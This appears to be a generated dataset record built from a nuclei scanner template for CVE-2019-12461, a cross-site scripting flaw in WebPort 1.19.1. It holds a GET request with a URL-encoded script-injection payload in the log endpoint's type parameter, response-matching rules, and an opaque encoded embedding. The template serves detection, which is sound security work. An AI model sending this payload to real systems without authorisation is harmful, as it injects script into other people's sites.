# Slot: bdbfa12cc6ad69c8
## Domain
security/nuclei/medium

## Invariant
WebPort 1.19.1 - Cross-Site Scripting

## Context
tags: cve, cve2019, xss, webport, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2019/CVE-2019-12461.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/log?type=%22%3C/script%3E%3Cscript%3Ealert(document.domain);%3C/script%3E%3Cscript%3E']

## Gate
- word part=body values=['"</script><script>alert(document.domain);</script><script>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
7uYD6x0I8AvxBRH4Chb9AusWCwIQDg/W7goM6/7R/e3vAw/v/v0NEQsL8A7n7fwICgMV9/0M+PIXEfgHCQXJIgcL8/b1/fL9/RgVEP/oAvv0Bf3+BQX4FxT99PIhAdn5Hv35f/gD/PwSBfHbAQAEBxHyEPvwCAsK/vYc/v4bAxnvFv4IAf4MFv3/Fgf5//zmBRQBEfrvCR7mAOQSAv/4Dgbx/DwHxwES/vvm+wjr8/v+DP0NCwTjGggB+foJE+3t8wYbIv/5CO4nDwP94wgC7voC7f0U9+gA9yIYE+cJ9I/z8g7l/QH6BB8kGOvU7/8O6vEC/Orw+A//Kv8H6QX9EuP+BQgFAv719/vkBPj27wcDAg0HGA389f4B/BAF6/QGChLrJ/nzKwYCAhbo/wgLCPcN+QgR8f8TAPLx6O8I/Jb4EhD58gjm3AsAB/4KABkd+AYE/Ag6Fv8E+QAJB+/9EQsIAgL/A/TrAPT8+fEL+QrhBP/4+AUIFOvy/Q3/AxHz

## Metadata
- source: marked
- severity: medium
